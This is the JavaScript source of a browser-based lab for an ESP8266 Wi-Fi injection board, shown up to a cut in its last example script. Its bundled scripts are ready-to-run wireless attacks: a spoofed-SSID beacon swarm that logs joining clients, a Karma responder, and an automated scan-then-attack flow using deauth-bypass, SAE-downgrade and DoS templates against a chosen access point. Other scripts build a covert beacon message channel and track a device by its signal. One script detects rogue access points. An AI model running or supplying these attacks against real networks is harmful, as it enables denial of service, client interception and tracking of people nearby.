// Motoko Python Lab: Pyodide + Monaco + xterm + a binary Web Serial bridge.
// Python (in the browser) builds 802.11 frames with the same pure-python builder
// as the CLI (motoko_frames.py) and drives the board over SLIP through the bridge.

import { WebSerialConnection, MockSerialConnection, T_INJECT, T_CH, T_FILTER, T_RECV, T_DEBUG } from "./serial.js";
import { flashFirmware } from "./flasher.js";

const PYODIDE_VERSION = "314.0.3";
const PYODIDE_INDEX_URL = `https://cdn.jsdelivr.net/pyodide/v${PYODIDE_VERSION}/full/`;
const MONACO_VERSION = "0.52.2";
const MONACO_BASE_URL = `https://cdn.jsdelivr.net/npm/monaco-editor@${MONACO_VERSION}/min/vs`;
const HOME = "/home/pyodide";

// Async dev methods the auto-await pass must know about (keep in sync with the shim).
const DEVICE_METHODS = ["connect", "disconnect", "handshake", "set_channel", "filter", "inject",
  "inject_burst", "recv", "debug", "sleep", "scan", "run_template", "prompt", "qr"];

const STARTER_SCRIPT = `# Motoko Python Lab — click Connect, then Run.  (Add ?demo=1 for a simulated board.)
from device import dev
import motoko

dev.connect()
print(dev.handshake())                 # {'version': 3, 'banner': 'Motoko v3 (S-Filter) Ready'}

# Passive recon: sniff 1/6/11 and list access points
for ap in dev.scan(ms=3000, channels=[1, 6, 11]):
    print(f"{ap['bssid']}  ch{ap['channel']:>2}  {ap['rssi']:>4} dBm  {ap.get('ssid','')}")

# Build a frame yourself and transmit it (authorized RF only):
beacon = motoko.beacon("MOTOKO-DEMO", "02:00:c0:ff:ee:01", channel=6)
sent = dev.inject_burst(beacon, count=20, interval=0.05)
print("sent", sent, "beacons")

print("templates:", ", ".join(motoko.templates()))
`;

const PYTHON_SHIM = `
import device_js, motoko, json

def _loads(x):
    return json.loads(x) if isinstance(x, str) else x

class Device:
    async def connect(self):
        await device_js.connect(); return self
    async def disconnect(self):
        await device_js.disconnect()
    async def handshake(self):
        return _loads(await device_js.handshake())
    async def set_channel(self, ch):
        await device_js.set_channel(int(ch))
    async def filter(self, mask=0x05):
        # bitmask: 0x01 mgmt, 0x02 ctrl, 0x04 data (default 0x05 = mgmt+data)
        await device_js.filter(int(mask))
    async def inject(self, frame):
        await device_js.inject(frame if isinstance(frame, str) else motoko.hexstr(frame))
    async def inject_burst(self, frame, count=1, interval=0.0, burst=1):
        h = frame if isinstance(frame, str) else motoko.hexstr(frame)
        return int(await device_js.inject_burst(h, int(count), float(interval), int(burst)))
    async def recv(self, ms=2000):
        frames = _loads(await device_js.recv(float(ms)))
        for f in frames:
            f.update({k: v for k, v in motoko.parse(f["hex"]).items() if k in ("ssid",)})
        return frames
    async def debug(self):
        return _loads(await device_js.debug())
    async def prompt(self, msg=""):
        return str(await device_js.prompt(str(msg)))
    async def qr(self, text, ecl="M"):
        return str(await device_js.qr(str(text), str(ecl)))
    async def sleep(self, seconds):
        await device_js.sleep(float(seconds))
    async def scan(self, ms=4000, channels=(1, 6, 11)):
        seen = {}
        per = max(300.0, float(ms) / max(1, len(channels)))
        for ch in channels:
            await self.set_channel(ch)
            for f in await self.recv(per):
                p = motoko.parse(f["hex"])
                if p.get("type") == 0 and p.get("subtype") in (8, 5):
                    seen[p["addr3"]] = {"bssid": p["addr3"], "channel": f["channel"],
                                        "rssi": f["rssi"], "ssid": p.get("ssid", "")}
        return list(seen.values())
    async def run_template(self, name, target=None, victim=None, count=None, burst=None, interval=None):
        t = motoko.TEMPLATES[name]; cfg = t.get("config", {}) or {}
        count = (cfg.get("count", 0) or 60) if count is None else count
        burst = cfg.get("burst", 1) if burst is None else burst
        interval = cfg.get("interval", 0.1) if interval is None else interval
        ch = (target or {}).get("channel")
        if ch: await self.set_channel(int(ch))
        frame = motoko.build_frame(t, target, victim)
        await self.inject_burst(frame, int(count), float(interval), int(burst))
        return motoko.hexstr(frame)

dev = Device()
`;

const el = (id) => document.querySelector(`#${id}`);
const ui = {
  gate: el("authGate"), gateAffirm: el("gateAffirm"),
  banner: el("compatibilityBanner"), connect: el("connectButton"), statusPill: el("statusPill"),
  run: el("runButton"), stop: el("stopButton"), clear: el("clearButton"),
  rawSerial: el("rawSerialToggle"), editor: el("editor"), fallbackEditor: el("fallbackEditor"),
  filesPanel: el("generatedFilesPanel"), filesList: el("generatedFilesList"),
  terminal: el("consoleTerminal"), templateSelect: el("templateSelect"), loadTemplate: el("loadTemplateButton"),
  flashButton: el("flashButton"), fwSelect: el("fwSelect")
};

const demoMode = new URLSearchParams(location.search).has("demo");
const serial = demoMode || !("serial" in navigator) ? new MockSerialConnection() : new WebSerialConnection();
const term = createTerminal(ui.terminal);

let pyodide = null, editorView = null, running = false, stopRequested = false;
let connected = false, showDebug = false;
let rxFrames = [];            // {t, rssi, channel, hex}
let debugLines = [];          // firmware debug strings
const generatedFiles = new Map();

// -------------------------------------------------------------------------- bridge
function hexToBytes(h) { const o = new Uint8Array(h.length >> 1); for (let i = 0; i < o.length; i++) o[i] = parseInt(h.substr(i * 2, 2), 16); return o; }

// The firmware blocks ~1ms (delay(1)) inside every inject while it hands the frame
// to the radio, and the ESP8266's hardware UART RX FIFO is only ~128 bytes (~one
// frame at 1 Mbaud). If the host streams frames back-to-back the FIFO overflows:
// most injected frames are silently dropped (a 64-SSID beacon swarm shows up as
// 1-2 networks), and a byte lost mid-frame can be misdecoded as a FILTER_SET
// command with a garbage mask -- which quietly turns off management-frame RX until
// the board is reset. Pacing each frame just under the firmware's drain rate keeps
// the FIFO from ever filling. Measured-safe default; tunable via ?pace=N.
const INJECT_PACE_MS = Math.max(0, Number(new URLSearchParams(location.search).get("pace")) || 2);
async function pacedInject(bytes) { await serial.sendFrame(T_INJECT, bytes); if (INJECT_PACE_MS) await sleep(INJECT_PACE_MS); }

function createBridge() {
  return {
    connect: async () => { await ensureConnected(); return true; },
    disconnect: async () => { await disconnect(); },
    handshake: async () => {
      throwIfStopped(); await ensureConnected();
      debugLines = [];
      await serial.resetPulse();
      const deadline = performance.now() + 2500;
      while (performance.now() < deadline) {
        throwIfStopped();
        const hit = debugLines.find((l) => /Motoko\s+v?(\d+)/i.test(l));
        if (hit) return JSON.stringify({ version: Number(/Motoko\s+v?(\d+)/i.exec(hit)[1]), banner: hit.trim() });
        await sleep(60);
      }
      return JSON.stringify({ version: null, banner: debugLines.at(-1) || "" });
    },
    set_channel: async (ch) => { throwIfStopped(); await ensureConnected(); await serial.sendFrame(T_CH, [Number(ch) & 0xff]); },
    filter: async (mask) => { throwIfStopped(); await ensureConnected(); await serial.sendFrame(T_FILTER, [Number(mask) & 0xff]); },
    inject: async (hex) => { throwIfStopped(); await ensureConnected(); await pacedInject(hexToBytes(String(hex))); },
    inject_burst: async (hex, count, interval, burst) => {
      await ensureConnected();
      const bytes = hexToBytes(String(hex)); let sent = 0;
      for (let i = 0; i < count; i += 1) {
        throwIfStopped();
        for (let k = 0; k < Math.max(1, burst); k += 1) { await pacedInject(bytes); sent += 1; }
        if (interval) await sleep(interval * 1000);
      }
      return sent;
    },
    recv: async (ms) => {
      throwIfStopped(); await ensureConnected();
      const start = rxFrames.length;
      await sleep(Number(ms) || 0);
      return JSON.stringify(rxFrames.slice(start).map((f) => ({ rssi: f.rssi, channel: f.channel, hex: f.hex })));
    },
    debug: async () => { throwIfStopped(); return JSON.stringify(debugLines.slice()); },
    prompt: async (msg) => {
      throwIfStopped();
      // window.prompt() blocks the main thread synchronously, so xterm never gets a
      // frame to paint pending output (e.g. the scan list, or the target you just
      // picked) before the modal appears. Wait for two paints first so the terminal
      // is up to date behind the dialog.
      await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
      await sleep(60);
      return window.prompt(String(msg)) || "";
    },
    qr: async (text, ecl = "M") => {
      // Offline ASCII QR via the vendored qrcode-generator (no micropip/internet).
      if (!window.qrcode) return "(QR library not loaded)";
      let q = null;
      for (const t of [0, 3, 5, 8, 12, 20, 40]) {
        try { const c = window.qrcode(t, ecl); c.addData(String(text)); c.make(); q = c; break; } catch (_) {}
      }
      if (!q) return "(QR: data too large)";
      const n = q.getModuleCount(), pad = 2;
      const light = (r, c) => (r < 0 || r >= n || c < 0 || c >= n) ? true : !q.isDark(r, c);  // outside = quiet zone (light)
      const rows = [];
      for (let r = -pad; r < n + pad; r += 2) {
        let line = "";
        for (let c = -pad; c < n + pad; c++) {
          const t = light(r, c), b = light(r + 1, c);   // render light modules as blocks -> correct polarity on a dark terminal
          line += t && b ? "█" : t ? "▀" : b ? "▄" : " ";
        }
        rows.push(line);
      }
      return rows.join("\n");
    },
    sleep: async (seconds) => { await sleep(Number(seconds) * 1000); }
  };
}

// -------------------------------------------------------------------------- auto-await (from the reference lab)
export function addImplicitAwaits(source) {
  const isCode = (line) => { const t = line.trim(); return t && !t.startsWith("#") && !/^(?:from|import)\s+/.test(t); };
  const awaitCalls = (text, names) => {
    const pattern = new RegExp(String.raw`(^|[^.\w])((?:dev|device)\.(?:${DEVICE_METHODS.join("|")})|(?:${names.join("|")}))\s*\(`, "g");
    return text.replace(pattern, (match, before, callee, offset, full) => {
      const preceding = full.slice(Math.max(0, offset - 12), offset + before.length);
      if (/\b(?:await|def|class)\s*$/.test(preceding)) return match;
      return `${before}await ${callee}(`;
    });
  };
  let lines = source.split("\n"); const asyncNames = new Set();
  for (let pass = 0; pass < 6; pass += 1) {
    const names = Array.from(asyncNames);
    const next = lines.map((line) => (isCode(line) ? awaitCalls(line, names.length ? names : ["\\0"]) : line));
    const promoted = promoteAsyncDefs(next, asyncNames);
    const changed = promoted.join("\n") !== lines.join("\n"); lines = promoted; if (!changed) break;
  }
  return lines.join("\n");
}
function promoteAsyncDefs(lines, asyncNames) {
  const output = lines.slice();
  for (let index = 0; index < output.length; index += 1) {
    const m = /^(\s*)def\s+(\w+)\s*\(/.exec(output[index]); if (!m) continue;
    const [, indent, name] = m;
    for (let c = index + 1; c < output.length; c += 1) {
      const line = output[c]; if (!line.trim()) continue;
      if (/^\s*/.exec(line)[0].length <= indent.length) break;
      if (/\bawait\s/.test(line)) { output[index] = output[index].replace(/^(\s*)def\s/, "$1async def "); asyncNames.add(name); break; }
    }
  }
  return output;
}

// -------------------------------------------------------------------------- Pyodide
async function loadPython() {
  writeConsole("Loading Python...\n", "system");
  for (let a = 0; typeof window.loadPyodide !== "function" && a < 200; a += 1) await sleep(50);
  if (typeof window.loadPyodide !== "function") throw new Error("Pyodide loader never became available.");
  pyodide = await window.loadPyodide({
    indexURL: PYODIDE_INDEX_URL,
    stdout: (t) => writeConsole(`${t}\n`),
    stderr: (t) => writeConsole(`${t}\n`, "error")
  });
  pyodide.registerJsModule("device_js", createBridge());

  // Build the `motoko` module from the shared pure-python builder + repo templates.
  let motokoSrc = "", templatesJson = "{}", ouiJson = "{}";
  try { motokoSrc = await (await fetch("motoko_frames.py")).text(); } catch (e) { writeConsole(`[could not load motoko_frames.py: ${e}]\n`, "error"); }
  try { templatesJson = await (await fetch("templates.json")).text(); } catch (e) { writeConsole(`[could not load templates.json: ${e}]\n`, "error"); }
  // Full IEEE OUI table (~40k vendors) so vendor() resolves real devices, not just
  // the small built-in fallback. Non-fatal if missing (built-in subset still works).
  try { ouiJson = await (await fetch("oui.json")).text(); } catch (e) { /* keep built-in OUI */ }
  pyodide.runPython(`
import sys, types, json
_m = types.ModuleType("motoko")
exec(${JSON.stringify(motokoSrc)}, _m.__dict__)
_m.TEMPLATES = json.loads(${JSON.stringify(templatesJson)})
_m.templates = lambda: sorted(_m.TEMPLATES)
try: _m.OUI.update(json.loads(${JSON.stringify(ouiJson)}))
except Exception: pass
sys.modules["motoko"] = _m
_d = types.ModuleType("device")
exec(${JSON.stringify(PYTHON_SHIM)}, _d.__dict__)
sys.modules["device"] = _d
`);
  populateTemplates();
  writeConsole(`Python ready (Pyodide ${pyodide.version}).${demoMode ? " Simulated board active." : ""}\n`, "system");
  updateUi();
}

async function runPython() {
  if (!pyodide || running) return;
  running = true; stopRequested = false;
  const before = snapshotFiles(); updateUi();
  try {
    const src = getCode();
    writeConsole("\n>>> run\n", "system");
    // Auto-load Pyodide packages the script imports (e.g. micropip for the QR mode).
    try { await pyodide.loadPackagesFromImports(src); } catch (_) {}
    await pyodide.runPythonAsync(addImplicitAwaits(src));
    writeConsole("\n[done]\n", "system");
  } catch (error) {
    const message = String(error?.message || error);
    if (stopRequested || /script stopped|KeyboardInterrupt/.test(message)) writeConsole("\n[stopped]\n", "system");
    else writeConsole(`\n${message}\n`, "error");
  } finally { collectGeneratedFiles(before); stopRequested = false; running = false; updateUi(); }
}
function stopPython() { if (!running) return; stopRequested = true; writeConsole("\n[stop requested]\n", "system"); }
function throwIfStopped() { if (stopRequested) throw new Error("script stopped"); }

// -------------------------------------------------------------------------- generated files (from reference)
function listFiles() {
  const fs = pyodide?.FS; if (!fs) return []; const files = [];
  const visit = (dir) => {
    let entries = []; try { entries = fs.readdir(dir); } catch { return; }
    for (const entry of entries) {
      if (entry === "." || entry === "..") continue;
      const path = `${dir}/${entry}`.replace(/\/+/g, "/");
      let stat = null; try { stat = fs.stat(path); } catch { continue; }
      if (fs.isDir(stat.mode)) visit(path);
      else if (fs.isFile(stat.mode)) {
        const mtime = stat.mtime instanceof Date ? stat.mtime.getTime() : Number(stat.mtime) || 0;
        files.push({ path, name: path.replace(`${HOME}/`, ""), size: Number(stat.size) || 0, signature: `${Number(stat.size) || 0}:${mtime}` });
      }
    }
  };
  visit(HOME); return files;
}
function snapshotFiles() { return new Map(listFiles().map((f) => [f.path, f.signature])); }
function collectGeneratedFiles(before) { for (const f of listFiles()) if (before.get(f.path) !== f.signature) generatedFiles.set(f.path, f); renderGeneratedFiles(); }
function renderGeneratedFiles() {
  ui.filesList.replaceChildren();
  const files = Array.from(generatedFiles.values()).sort((a, b) => a.name.localeCompare(b.name));
  ui.filesPanel.hidden = files.length === 0;
  for (const f of files) {
    const row = document.createElement("div"); row.className = "generated-file";
    const name = document.createElement("span"); name.textContent = f.name;
    const size = document.createElement("span"); size.className = "generated-file-meta"; size.textContent = formatBytes(f.size);
    const btn = document.createElement("button"); btn.type = "button"; btn.textContent = "Download";
    btn.addEventListener("click", () => downloadFile(f));
    row.append(name, size, btn); ui.filesList.append(row);
  }
  fitTerminal();
}
function downloadFile(file) {
  let data = null; try { data = pyodide.FS.readFile(file.path); } catch (e) { writeConsole(`[unable to read ${file.name}: ${e.message || e}]\n`, "error"); return; }
  const url = URL.createObjectURL(new Blob([data], { type: "application/octet-stream" }));
  const link = document.createElement("a"); link.href = url; link.download = file.name.split("/").pop();
  document.body.append(link); link.click(); link.remove(); URL.revokeObjectURL(url);
}
function formatBytes(s) { return s < 1024 ? `${s} B` : s < 1048576 ? `${(s / 1024).toFixed(1)} KB` : `${(s / 1048576).toFixed(1)} MB`; }

// -------------------------------------------------------------------------- connection
async function ensureConnected() { if (!connected) await connect(); }
async function connect() {
  if (connected) return;
  await serial.connect({ baudRate: 1000000 });
  connected = true; writeConsole("[serial connected @ 1,000,000 baud]\n", "system"); updateUi();
}
async function disconnect() { if (!connected) return; await serial.disconnect("Disconnected"); connected = false; writeConsole("[serial disconnected]\n", "system"); updateUi(); }

serial.addEventListener("frame", (event) => {
  const { type, payload } = event.detail;
  if (type === T_RECV && payload.length > 12) {
    const rssi = payload[0] > 127 ? payload[0] - 256 : payload[0];
    const channel = payload[10] & 0x0f;
    let hex = ""; for (let i = 12; i < payload.length; i += 1) hex += payload[i].toString(16).padStart(2, "0");
    rxFrames.push({ t: performance.now(), rssi, channel, hex });
    if (rxFrames.length > 20000) rxFrames = rxFrames.slice(-10000);
  } else if (type === T_DEBUG) {
    const text = new TextDecoder().decode(payload);
    debugLines.push(text); if (debugLines.length > 500) debugLines = debugLines.slice(-500);
    if (showDebug) writeConsole(`[FW] ${text}\n`, "system");
  }
});
serial.addEventListener("status", (event) => { connected = event.detail.state === "connected"; updateUi(); });
serial.addEventListener("error", (event) => writeConsole(`[serial error: ${event.detail.message}]\n`, "error"));

// -------------------------------------------------------------------------- templates / examples
const EXAMPLES = {
  "Starter": STARTER_SCRIPT,
  "Diagnostics (is my board OK?)": `# Run this first if scans come back empty. It RESETS the board (which cures a
# receiver that a prior beacon swarm / heavy inject left wedged), reports the
# firmware version, then listens on 1/6/11 and prints what it actually hears.
from device import dev
import motoko
dev.connect()
hs = dev.handshake()                               # reset + read boot banner
print("firmware:", hs.get('banner', '?'), "(v%s)" % hs.get('version', '?'))
dev.filter(0x01 | 0x04)                            # mgmt (beacons/probes) + data
CHANNELS = [1, 6, 11]
DWELL_MS = 1500
total = 0
for ch in CHANNELS:
    dev.set_channel(ch)
    frames = dev.recv(DWELL_MS)
    ps = [motoko.parse(f['hex']) for f in frames]
    mgmt = sum(1 for p in ps if p.get('type') == 0)
    data = sum(1 for p in ps if p.get('type') == 2)
    aps  = len({p.get('addr3') for p in ps if p.get('subtype') in (8, 5)})
    total += len(frames)
    print(f"  ch{ch:>2}: {len(frames):4} frames ({mgmt} mgmt, {data} data), ~{aps} APs")
print("")
if total == 0:
    print("NO FRAMES HEARD. If you're on real hardware: check the antenna + USB cable,")
    print("try a different channel, or reflash. (In demo mode a low count is normal.)")
else:
    print(f"HEALTHY: {total} frames received across {CHANNELS}. RX is working.")
`,
  "Scan / recon": `from device import dev
CHANNELS = [1, 6, 11]
DWELL_MS = 1500                          # time spent listening on EACH channel
total_ms = DWELL_MS * len(CHANNELS)      # dev.scan splits its ms budget evenly across the channels
dev.connect(); print(dev.handshake())
print(f"Scanning {CHANNELS}: {DWELL_MS} ms/channel -> {total_ms/1000:.1f} s total")
aps = dev.scan(ms=total_ms, channels=CHANNELS)
for ap in sorted(aps, key=lambda a: a['rssi'], reverse=True):
    print(f"{ap['bssid']}  ch{ap['channel']:>2}  {ap['rssi']:>4} dBm  {ap.get('ssid','')}")
print(f"{len(aps)} APs found in {total_ms/1000:.1f} s ({DWELL_MS} ms/channel x {len(CHANNELS)} channels)")
`,
  "Beacon swarm + join capture": `# Flood these SSIDs as fake APs; print any client that tries to join one.
# Edit SSIDS freely — this IS the beacon list (adapted from CatGotYourPassword).
# (motoko.SWARM_SSIDS holds the same default list if you'd rather not inline it.)
from device import dev
import motoko
SSIDS = [
    "A_Guest", "Ace Hotel", "Americas Best Value Inn", "Amoeba - Guest", "Budget Inn",
    "CableWiFi", "Camden", "CenterWiFi", "CityofLosAngelesGuest", "CoffeeBeanWifi",
    "Comfort Inn", "Cricket-Guest", "DHS_Guest", "DaysInnOnline", "Dennys_Guest_WIFI",
    "FBI-SurveillanceVan", "Google Starbucks", "Guest", "Guest T-Mobile", "Guestnet",
    "Hazelitas-guest", "Hollywood Guest Inn", "Hollywood Palms Inn & Suites",
    "JWMarriott_GUEST", "JWMarriott_LOBBY", "Jacks_Guest", "LAFILM Guest", "LATTC-Visitor",
    "LATimes-Guest", "LAUSD-Guest", "LAX-C guest", "McDonalds Free WiFi", "Moment Hotel",
    "Netflix", "Oh Ranger! Wi-Fi", "PATH Wifi", "Paulist-guest", "Philz Coffee",
    "Public Health Guest", "Rodeway Inn", "Roosevelt", "SETUP", "Saharan Motor Hotel",
    "Sandhouse Wi-Fi", "Staff", "Starbucks WiFi", "Stella Barra Guest", "Students",
    "Sunset 8 Motel", "THEMELT", "TWCWiFi", "TWGuest", "Tender Greens", "URBAN_GUEST_WIFI",
    "USC Guest Wireless", "WHOPPERWIFI", "WK-Guest", "WL-GUEST", "WLAN-GUEST",
    "Wendys_Guest", "WlanVPN", "admin-guest", "att-wifi", "attwifi",
]
dev.connect(); dev.handshake()                       # reset -> clean board state (see note below)
dev.set_channel(6)
bssid = lambda i: "02:00:ca:fe:00:%02x" % i          # fake-AP MAC per SSID (edit the scheme freely)
frames = [motoko.beacon(s, bssid(i), channel=6) for i, s in enumerate(SSIDS)]
bssid2ssid = {bssid(i): s for i, s in enumerate(SSIDS)}
# dev.inject() is auto-paced (~2 ms/frame). Injecting all 64 back-to-back with NO
# pacing overruns the ESP8266's TX queue -> most beacons never leave the radio (your
# phone sees 1-2), AND it wedges the board's receiver until reset. Pacing fixes both:
# on the bench ~26-39 of the 64 SSIDs show up in any one phone scan. Keep the listen
# window short so beaconing stays near-continuous between scans.
print(f"Swarming {len(SSIDS)} SSIDs on ch6 + watching for clients. Stop to end.")
print("(demo mode fakes one client joining; a real board prints actual clients)")
seen = set()
while True:
    for f in frames:
        dev.inject(f)
    for fr in dev.recv(120):                         # brief listen for join attempts to our fake APs
        p = motoko.parse(fr['hex'])
        if p.get('subtype') in (0, 2, 11) and p.get('addr1') in bssid2ssid:
            key = (p['addr2'], p['addr1'])
            if key not in seen:
                seen.add(key)
                print(f"[JOIN] {p['addr2']} -> '{bssid2ssid[p['addr1']]}'  ({fr['rssi']} dBm)")
`,
  "Secret Candle (hide a message in beacons)": `# Secret Candle — a covert channel over ordinary-looking Wi-Fi beacons.
# SEND lights a beacon whose SSID is a harmless cover name, while your real message
# rides ENCRYPTED inside the beacon's BSSID + a vendor information element. RECEIVE is
# the same script in reverse: it sniffs beacons and prints any it can decrypt.
# The KEY decides BOTH the encryption AND *where* the data hides (which BSSID marker +
# vendor OUI) — so without the key it's just another access point. Share the key out of
# band. Authorized RF only.
from device import dev
import motoko, hashlib, struct, os

MODE    = "send"                    # "send" to transmit, "receive" to listen
KEY     = "candlelight"             # shared secret — BOTH sides must set the same key
SSID    = "Free Coffee"             # the innocent cover name everyone sees
MESSAGE = "meet at the docks 9pm"   # your hidden message (send mode; keep under ~50 chars)
CHANNEL = 6

def keystream(key32, nonce, n):     # SHA-256 in counter mode -> a keystream to XOR with
    out = b""; i = 0
    while len(out) < n:
        out += hashlib.sha256(key32 + nonce + struct.pack(">I", i)).digest(); i += 1
    return out[:n]
def xor(a, b): return bytes(x ^ y for x, y in zip(a, b))
def where(key):                     # key -> (BSSID marker, vendor OUI): no key, no candle
    t = hashlib.sha256(key.encode() + b"secret-candle").digest()
    return t[0:2], t[2:5]

marker, oui = where(KEY)
key32 = hashlib.sha256(KEY.encode()).digest()

if MODE == "send":
    pt = MESSAGE.encode("utf-8")
    # The ESP8266 truncates received frames to ~112 bytes, and the carrier IE sits right
    # after the SSID, so how much message fits depends on the cover-SSID length. Budget =
    # 108 (112 minus a safety margin) - header/fixed(36) - SSID IE(2+len) - vendor(2+3) - nonce/mac/len(6).
    max_msg = 108 - (36 + 2 + len(SSID.encode("utf-8")) + 2 + 3 + 6)
    if len(pt) > max_msg:
        print(f"Message is {len(pt)} bytes but only {max_msg} fit under cover SSID '{SSID}'.")
        print("Shorten the message, or use a shorter cover SSID.")
    else:
        try: nonce = os.urandom(4)
        except Exception: nonce = hashlib.sha256((KEY + MESSAGE).encode()).digest()[:4]
        ct  = xor(pt, keystream(key32, nonce, len(pt)))
        mac = hashlib.sha256(key32 + b"MAC" + nonce + ct).digest()[:4]     # so a wrong key is detected
        bssid = "02:%02x:%02x:%02x:%02x:%02x" % (marker[0], marker[1], nonce[0], nonce[1], nonce[2])
        carrier = (oui + nonce[3:4] + mac + bytes([len(ct)]) + ct).hex()   # OUI|nonce|mac|len|ciphertext
        frame = motoko.beacon(SSID, bssid, channel=CHANNEL, extra_ies=[{"id": 221, "value_hex": carrier}])
        dev.connect(); dev.handshake(); dev.set_channel(CHANNEL)
        print(f"Candle lit: '{SSID}' is beaconing {len(ct)} hidden bytes on ch{CHANNEL}.")
        print(f"A normal scan just sees an AP named '{SSID}'; only the key '{KEY}' reveals the message. Stop to end.")
        while True:
            dev.inject(frame)
else:  # receive
    dev.connect(); dev.handshake(); dev.set_channel(CHANNEL)
    print(f"Listening on ch{CHANNEL} for Secret Candles (key '{KEY}'). Stop to end.")
    seen = set()
    while True:
        for fr in dev.recv(1500):
            p = motoko.parse(fr['hex'])
            if p.get('subtype') != 8: continue                            # beacons only
            bb = bytes.fromhex(p.get('addr3', '000000000000').replace(':', ''))
            if len(bb) != 6 or bb[0] != 0x02 or bb[1:3] != marker: continue   # not one of ours
            for iid, val in motoko.ies(fr['hex']):
                if iid == 221 and val[:3] == oui and len(val) >= 9:
                    nonce = bb[3:6] + val[3:4]
                    mac, ln = val[4:8], val[8]; ct = val[9:9 + ln]
                    if hashlib.sha256(key32 + b"MAC" + nonce + ct).digest()[:4] != mac: continue
                    msg = xor(ct, keystream(key32, nonce, len(ct))).decode("utf-8", "replace")
                    k = (p['addr3'], bytes(ct))
                    if k not in seen:
                        seen.add(k)
                        print(f"[CANDLE] cover '{p.get('ssid','')}' carries: {msg}   ({fr['rssi']} dBm)")
`,
  "Karma responder": `# Answer any directed probe with a matching AP; log the clients.
# Serving a captive portal (birthday page) needs AP-mode firmware — see
# site/portals/birthday.html. The radio pipe does the karma responses + capture.
from device import dev
import motoko
dev.connect(); dev.handshake()          # reset first: a prior swarm can leave RX wedged
dev.set_channel(6)
dev.filter(0x01 | 0x04)                  # receive mgmt (probes) + data
BSSID = "02:00:c0:ff:ee:0a"
print("Karma active — answering directed probes + logging clients. Stop to end.")
seen = set()
while True:
    for fr in dev.recv(500):
        p = motoko.parse(fr['hex'])
        if p.get('subtype') == 4 and p.get('ssid'):        # directed probe request
            dev.inject(motoko.probe_resp(p['ssid'], BSSID, p['addr2']))
            k = (p['addr2'], p['ssid'])
            if k not in seen:
                seen.add(k); print(f"[KARMA] {p['addr2']} asked for '{p['ssid']}' ({fr['rssi']} dBm) -> answered")
        elif p.get('subtype') in (0, 2, 11) and p.get('addr1') == BSSID:
            print(f"[JOIN] {p['addr2']} associating to the karma AP")
`,
  "Pineapple detector": `# Probe for SSIDs that don't exist. A real AP stays silent; a Karma/Pineapple answers.
# Edit FAKES freely — these are the bogus network names we probe for (nothing should own them).
from device import dev
import motoko
FAKES   = ["Pineapple%d" % i for i in range(1, 35)]   # 34 names no real AP should host
SRC     = "02:00:de:ad:be:01"                          # MAC our probe requests are sent from
CHANNEL = 6
dev.connect(); dev.handshake()                          # reset first for clean RX
dev.set_channel(CHANNEL)
fakes = set(FAKES)
print(f"Probing {len(FAKES)} non-existent SSIDs on ch{CHANNEL}. Anything that answers is a Karma/Pineapple AP. Stop to end.")
suspects = {}
while True:
    for s in FAKES:
        dev.inject(motoko.probe_req(s, SRC))
    for fr in dev.recv(600):
        p = motoko.parse(fr['hex'])
        if p.get('subtype') == 5 and p.get('ssid') in fakes:     # probe RESPONSE to a fake SSID
            b = p['addr3']
            if b not in suspects:
                suspects[b] = set()
                print(f"[PINEAPPLE?] {b} answered fake '{p['ssid']}' ({fr['rssi']} dBm)")
            suspects[b].add(p['ssid'])
`,
  "Foxhunter (track by signal)": `# Track a BSSID or client MAC by signal. Move the antenna — a longer bar = closer.
from device import dev
import motoko
TARGET = "aa:bb:cc:dd:ee:ff"   # <- set to a BSSID/MAC from a scan
CHANNEL = 6
dev.connect(); dev.handshake()                 # reset first for clean RX
dev.set_channel(CHANNEL)
print(f"Foxhunting {TARGET} on ch{CHANNEL}. Stop to end.")
while True:
    best = None
    for fr in dev.recv(500):
        p = motoko.parse(fr['hex'])
        if TARGET in (p.get('addr1'), p.get('addr2'), p.get('addr3')):
            if best is None or fr['rssi'] > best:
                best = fr['rssi']
    if best is None:
        print("  ... not heard (try another channel?)")
    else:
        bars = '#' * max(0, min(50, int((best + 100) / 2)))
        print(f"{best:4} dBm | {bars}")
`,
  "Auto (scan -> target -> attack)": `# Scan, pick a target, deploy a template, confirm activity. Authorized RF only.
from device import dev
import motoko
CHANNELS  = [1, 6, 11]
DWELL_MS  = 1500                                   # per channel; total = DWELL_MS * len(CHANNELS)
TEMPLATES = ["vanhoef_csa", "vanhoef_quiet", "vanhoef_deauth_bypass", "vanhoef_sae_downgrade",
             "vanhoef_tim_drain", "vanhoef_power", "vanhoef_ht_dos", "karma"]   # menu — edit freely
VICTIM    = "ff:ff:ff:ff:ff:ff"                    # for directed templates (fake_eapol/ps_spoof/airsnitch)
COUNT, BURST = 60, 2                               # frames per target, copies per frame
dev.connect(); dev.handshake()
aps = sorted(dev.scan(ms=DWELL_MS*len(CHANNELS), channels=CHANNELS), key=lambda a: a['rssi'], reverse=True)
if not aps:
    print("No APs found.")
else:
    for i, a in enumerate(aps):
        print(f"{i:2}  {a['bssid']}  ch{a['channel']:>2}  {a['rssi']:>4} dBm  {a.get('ssid','')}")
    idx = int(dev.prompt("Target # ?") or "0")
    tgt = aps[idx]
    name = dev.prompt("Template? " + " / ".join(TEMPLATES)) or TEMPLATES[0]
    tmpl = name if name in motoko.TEMPLATES else "vanhoef_" + name
    target = {"bssid": tgt['bssid'], "ssid": tgt.get('ssid',''), "channel": tgt['channel']}
    print(f"Deploying {tmpl} against {tgt.get('ssid','')} {tgt['bssid']} ch{tgt['channel']} ...")
    hexf = dev.run_template(tmpl, target=target, victim={"mac": VICTIM}, count=COUNT, burst=BURST)
    print("on air:", hexf[:48], "...")
    print(len(dev.recv(2000)), "frames seen on the channel after")
`,
  "Client hunter (who's connected)": `# Find APs + clients; tag each with its vendor (OUI) and whether a client is
# CONNECTED to an AP or just PROBING (unassociated). Passive — nothing is transmitted.
from device import dev
import motoko
CHANNELS = [1, 6, 11]
DWELL_MS = 2500                                    # listen per channel
dev.connect(); dev.handshake()                    # reset first: a prior swarm/inject can leave RX wedged
dev.filter(0x01 | 0x04)                           # receive mgmt (beacons/probes) + data
aps = {}       # bssid -> ssid
clients = {}   # mac  -> {"bssid": set(), "probes": set()}
uni = lambda a: bool(a) and (int(a[:2], 16) & 1) == 0     # real unicast MAC (skip broadcast/multicast)
print(f"Hunting on {CHANNELS}, {DWELL_MS} ms each ...")
for ch in CHANNELS:
    dev.set_channel(ch)
    for fr in dev.recv(DWELL_MS):
        p = motoko.parse(fr['hex']); ty, st = p.get('type'), p.get('subtype')
        if ty == 0 and st in (8, 5):                          # beacon / probe-resp = an AP
            aps[p['addr3']] = p.get('ssid', '')
